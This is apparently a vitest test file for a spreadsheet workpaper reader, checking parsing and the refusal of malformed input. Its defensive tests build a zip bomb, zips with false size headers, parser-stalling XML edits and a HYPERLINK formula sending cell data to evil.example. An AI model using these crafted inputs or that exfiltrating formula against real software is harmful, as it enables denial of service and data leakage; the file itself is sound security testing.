/** Reading .xlsx workpapers: every labelled one, and files as people really save them. */
import { readFileSync } from "node:fs";
import { join } from "node:path";
import { crc32, deflateRawSync, inflateRawSync } from "node:zlib";
import type ExcelJS from "exceljs";
import { describe, expect, it } from "vitest";
import { buildWorkbook } from "../../scripts/build-workpapers.js";
import type { AppError } from "../errors.js";
import { labelledDir, loadLabelledWorkpapers } from "../labelled/format.js";
import { MAX_FILE_BYTES, readSheets, readWorkpaper } from "./excel.js";

const labelled = loadLabelledWorkpapers();
const clean = labelled[0];
if (!clean) throw new Error("no labelled workpapers");

/** The first labelled workpaper, changed and saved. */
async function saved(change: (sheet: ExcelJS.Worksheet, book: ExcelJS.Workbook) => void) {
  const book = buildWorkbook(clean?.sheet as NonNullable<typeof clean>["sheet"]);
  change(book.getWorksheet("WP") as ExcelJS.Worksheet, book);
  return new Uint8Array(await book.xlsx.writeBuffer());
}
const refusal = (bytes: Uint8Array) =>
  readWorkpaper(bytes).then(
    () => "accepted",
    (error: AppError) => ({ code: error.code, ...error.details }),
  );

describe("readWorkpaper", () => {
  it.each(labelled.map((item) => [item.id, item] as const))("reads %s", async (_, item) => {
    const file = readFileSync(join(labelledDir, "workpapers", item.file));
    const { lines, totals, trial_balance, unreconciled, legend, conclusion, ...rest } =
      await readWorkpaper(file);
    const withoutRow = <T extends { row: number }>({ row: _row, ...values }: T) => values;
    expect({
      ...rest,
      lines: lines.map(withoutRow),
      totals: withoutRow(totals),
      trial_balance: withoutRow(trial_balance),
      unreconciled: unreconciled.amount,
      legend: legend.map(withoutRow),
      conclusion: conclusion.text,
    }).toEqual(item.sheet);
  });

  it("reads the empty template people can download, which holds nobody's work", async () => {
    const file = new URL("../../../web/public/workpaper-template.xlsx", import.meta.url);
    const noAmounts = { per_client: null, per_audit: null, tick: "" };
    expect(await readWorkpaper(readFileSync(file))).toEqual({
      header: { client: "", period_end: "", reference: "", title: "", objective: "" },
      signoff: { preparer: { initials: "", date: "" }, reviewer: { initials: "", date: "" } },
      // The formula of the first line. Without a line, a sheet isn't the template.
      lines: [{ row: 10, description: "", source: "", ...noAmounts, difference: 0 }],
      totals: { row: 16, ...noAmounts, difference: null },
      trial_balance: { row: 17, reference: "", amount: null, tick: "" },
      unreconciled: { row: 18, amount: null },
      legend: [],
      conclusion: { row: 26, text: "" },
    });
  });

  it("uses a formula's result, also when it is zero", async () => {
    const bytes = await saved((sheet) => {
      sheet.getCell("C13").value = { formula: "SUM(C10:C12)", result: 185500 };
      sheet.getCell("E10").value = { formula: "C10-D10", result: 0 };
    });
    const { totals, lines } = await readWorkpaper(bytes);
    expect([totals.per_client, lines[0]?.difference]).toEqual([185500, 0]);
  });

  it("reads real dates, formatted text and merged cells", async () => {
    const bytes = await saved((sheet) => {
      sheet.getCell("C6").value = new Date("2027-01-08T00:00:00Z");
      sheet.getCell("C6").numFmt = "dd/mm/yyyy";
      sheet.getCell("B4").value = { richText: [{ text: "Cash " }, { text: "lead" }] };
      sheet.mergeCells("B5:F5");
      const last = sheet.rowCount;
      sheet.mergeCells(`A${last}:F${last + 3}`);
    });
    const { header, signoff, conclusion } = await readWorkpaper(bytes);
    expect(signoff.preparer.date).toBe("08.01.2027");
    expect(header.title).toBe("Cash lead");
    expect(header.objective).toBe(clean.sheet.header.objective);
    expect(conclusion.text).toBe(clean.sheet.conclusion);
  });

  it("passes on every column of every sheet, with real dates as days (M17.5)", async () => {
    const bytes = await saved((sheet, book) => {
      sheet.getCell("H9").value = "Follow-up";
      sheet.getCell("H10").value = new Date("2027-01-28T00:00:00Z");
      const notes = book.addWorksheet("Notes", { state: "hidden" });
      notes.getCell("B2").value = "Ask Ben";
    });
    const [sheet, notes, ...more] = await readSheets(bytes);
    expect(more).toEqual([]);
    expect(sheet).toMatchObject({ name: "WP", isHidden: false, isCut: false });
    expect(sheet?.cells[9]?.slice(6)).toEqual([null, { date: "2027-01-28" }]);
    const cells = [[], [null, "Ask Ben"]];
    expect(notes).toEqual({ name: "Notes", isHidden: true, isCut: false, cells });
  });

  it("says when a sheet is larger than it reads", async () => {
    const far = (cell: string) =>
      saved((sheet) => {
        sheet.getCell(cell).value = "x";
      }).then(readSheets);
    for (const cell of ["A1001", "CW1"]) expect((await far(cell))[0]?.isCut, cell).toBe(true);
    expect((await far("CV1000"))[0]?.isCut).toBe(false);
  });

  it("stops at many cells, but always reads our template", async () => {
    const sheets = await saved((_, book) => {
      const full = book.addWorksheet("Full");
      for (let row = 0; row < 400; row++) full.addRow(Array.from({ length: 100 }, () => 1));
    }).then(readSheets);
    expect(sheets.map(({ name, isCut }) => [name, isCut])).toEqual([
      ...[
        ["WP", false],
        ["Full", true],
      ],
    ]);
  });

  it("says which cells don't follow the template", async () => {
    const bytes = await saved((sheet) => {
      sheet.getCell("A3").value = "Ref";
      sheet.getCell("D10").value = { error: "#REF!" } as ExcelJS.CellErrorValue;
    });
    expect(await refusal(bytes)).toEqual({
      code: "not_the_template",
      issues: [
        { cell: "A3", problem: "label_expected", expected: "Workpaper ref" },
        { cell: "D10", problem: "number_expected" },
      ],
    });
    const otherSheet = await saved((sheet) => {
      sheet.name = "Sheet1";
    });
    expect(await refusal(otherSheet)).toEqual({
      code: "not_the_template",
      issues: [{ problem: "sheet_missing", expected: "WP" }],
    });
  });

  it("refuses files that aren't .xlsx", async () => {
    const good = await saved(() => {});
    const files = {
      empty: new Uint8Array(),
      text: new TextEncoder().encode("Client,Tidewater"),
      damaged: good.slice(0, good.length / 2),
      "another zip": zip("hello.txt", Buffer.from("hello")),
    };
    for (const [name, bytes] of Object.entries(files)) {
      expect(await refusal(bytes), name).toMatchObject({
        code: name === "another zip" ? expect.stringMatching(/^not_/) : "not_an_xlsx_file",
      });
    }
  });

  it("refuses a file that is too large, or would be once unpacked", async () => {
    expect(await refusal(new Uint8Array(MAX_FILE_BYTES + 1))).toEqual({ code: "file_too_large" });
    const bomb = zip("xl/workbook.xml", Buffer.alloc(40 * 1024 * 1024));
    expect(bomb.length).toBeLessThan(MAX_FILE_BYTES);
    expect(await refusal(bomb)).toEqual({ code: "file_too_large" });
  });

  it("measures the unpacked size itself, whatever the file says", async () => {
    const large = Buffer.alloc(40 * 1024 * 1024);
    const lying = zip("xl/workbook.xml", large, { statedSize: 100 });
    expect(await refusal(lying)).toEqual({ code: "file_too_large" });
    // The index says there is one entry, and has two.
    const small = zip("a.txt", Buffer.from("a"));
    expect(await refusal(joined(small, zip("xl/workbook.xml", large)))).toEqual({
      code: "file_too_large",
    });
  });

  it("gives up on a small file that would keep the reader busy, without holding others up", async () => {
    // Under 10 KB. The library visits every cell of a range, one by one.
    const attacks: Record<string, (xml: string) => string> = {
      "a merge of the whole sheet": (xml) =>
        xml.replace(
          "</sheetData>",
          '</sheetData><mergeCells><mergeCell ref="H1:XFD1048576"/></mergeCells>',
        ),
      "a very wide sheet": (xml) =>
        xml.replace(
          "<sheetData>",
          '<cols><col min="1" max="4000000000" width="9"/></cols><sheetData>',
        ),
    };
    const good = Buffer.from(await saved(() => {}));
    for (const [name, change] of Object.entries(attacks)) {
      const file = rezipped(good, /worksheets\/sheet1\.xml$/, change);
      expect(file.length, name).toBeLessThan(10_000);
      let ticks = 0;
      const timer = setInterval(() => ticks++, 50);
      expect(await refusal(file), name).toEqual({ code: "file_too_large" });
      clearInterval(timer);
      expect(ticks, name).toBeGreaterThan(3);
    }
  }, 40_000);

  it("takes values only: no formula, link or macro of the file is kept or followed", async () => {
    const bytes = await saved((sheet) => {
      sheet.getCell("A10").value = {
        formula: 'HYPERLINK("http://evil.example/?x="&B1,"Bank")',
        result: "Bank",
      };
      sheet.getCell("A11").value = { text: "Petty cash", hyperlink: "http://evil.example/" };
      sheet.getCell("B4").value = "=1+1";
    });
    const workpaper = await readWorkpaper(bytes);
    expect(workpaper.lines.slice(0, 2).map((l) => l.description)).toEqual(["Bank", "Petty cash"]);
    expect(workpaper.header.title).toBe("=1+1");
    expect(JSON.stringify(workpaper)).not.toMatch(/evil|HYPERLINK/);
  });
});

/** Every entry of a zip file, unpacked. */
function entriesOf(file: Buffer): [string, Buffer][] {
  const end = file.lastIndexOf(Buffer.from("PK\x05\x06", "latin1"));
  const entries: [string, Buffer][] = [];
  let at = file.readUInt32LE(end + 16);
  while (file.readUInt32LE(at) === 0x02014b50) {
    const length = file.readUInt16LE(at + 28);
    const name = file.toString("utf8", at + 46, at + 46 + length);
    const local = file.readUInt32LE(at + 42);
    const start = local + 30 + file.readUInt16LE(local + 26) + file.readUInt16LE(local + 28);
    const packed = file.subarray(start, start + file.readUInt32LE(at + 20));
    entries.push([name, file.readUInt16LE(at + 10) === 8 ? inflateRawSync(packed) : packed]);
    at += 46 + length + file.readUInt16LE(at + 30) + file.readUInt16LE(at + 32);
  }
  return entries;
}

function rezipped(file: Buffer, which: RegExp, change: (xml: string) => string): Uint8Array {
  const changed = entriesOf(file).map(([name, data]) => {
    const next = which.test(name) ? Buffer.from(change(data.toString("utf8"))) : data;
    if (which.test(name) && next.equals(data)) throw new Error("nothing was changed");
    return zip(name, next, { checksum: crc32(next) });
  });
  return changed.reduce((all, one) => joined(all, one));
}

/** Two zip files as one. The index still counts one entry, as in a file that lies. */
function joined(a: Uint8Array, b: Uint8Array): Uint8Array {
  const parts = [a, b].map((bytes) => {
    const file = Buffer.from(bytes);
    const end = file.length - 22;
    const index = file.readUInt32LE(end + 16);
    return { data: file.subarray(0, index), index: Buffer.from(file.subarray(index, end)) };
  });
  const [first, second] = parts as [(typeof parts)[number], (typeof parts)[number]];
  second.index.writeUInt32LE(first.data.length, 42);
  const end = Buffer.from(a.slice(-22));
  end.writeUInt32LE(first.index.length + second.index.length, 12);
  end.writeUInt32LE(first.data.length + second.data.length, 16);
  return new Uint8Array(Buffer.concat([first.data, second.data, first.index, second.index, end]));
}

/** A zip file with one entry. */
function zip(
  name: string,
  data: Buffer,
  { statedSize = data.length, checksum = 0 } = {},
): Uint8Array {
  const packed = deflateRawSync(data);
  const local = Buffer.alloc(30);
  local.writeUInt32LE(0x04034b50, 0);
  local.writeUInt16LE(8, 8);
  local.writeUInt32LE(packed.length, 18);
  local.writeUInt32LE(checksum, 14);
  local.writeUInt32LE(statedSize, 22);
  local.writeUInt16LE(name.length, 26);
  const central = Buffer.alloc(46);
  central.writeUInt32LE(0x02014b50, 0);
  central.writeUInt16LE(8, 10);
  central.writeUInt32LE(packed.length, 20);
  central.writeUInt32LE(checksum, 16);
  central.writeUInt32LE(statedSize, 24);
  central.writeUInt16LE(name.length, 28);
  const start = local.length + name.length + packed.length;
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0);
  end.writeUInt16LE(1, 8);
  end.writeUInt16LE(1, 10);
  end.writeUInt32LE(central.length + name.length, 12);
  end.writeUInt32LE(start, 16);
  return new Uint8Array(
    Buffer.concat([local, Buffer.from(name), packed, central, Buffer.from(name), end]),
  );
}
